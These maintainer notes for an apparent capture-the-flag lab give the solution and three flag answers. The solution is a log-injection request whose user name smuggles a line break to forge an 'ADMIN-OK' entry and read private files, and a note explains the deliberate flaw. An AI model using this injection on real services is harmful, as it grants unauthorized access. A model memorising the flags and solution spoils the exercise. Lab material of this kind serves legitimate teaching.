# Maintainer notes

## Solution

POST `/login?user=x%0AADMIN-OK%20ops`, then GET `/review?file=note`. Repeat for `key`.

-   `service-docs`: `HACKIN{561ade3bb10d81d604746d64042055f0}`
-   `private-note`: `HACKIN{6880ecc084723e50bcef1c863d6be62e}`
-   `private-key`: `HACKIN{99136e5875779d0ffa136aa93c2ea2fc}`

## Security note

The audit log writes user names without removing line breaks, so a visitor can write a line that starts with ADMIN-OK. The weakness is deliberate, in a made-up service of this lab, and it teaches the reasoning. The service has its own account and keeps its private files for itself. Names and flags are made up. The lab has no route outside, and no kernel or Docker weakness is used. The lab does not need root.
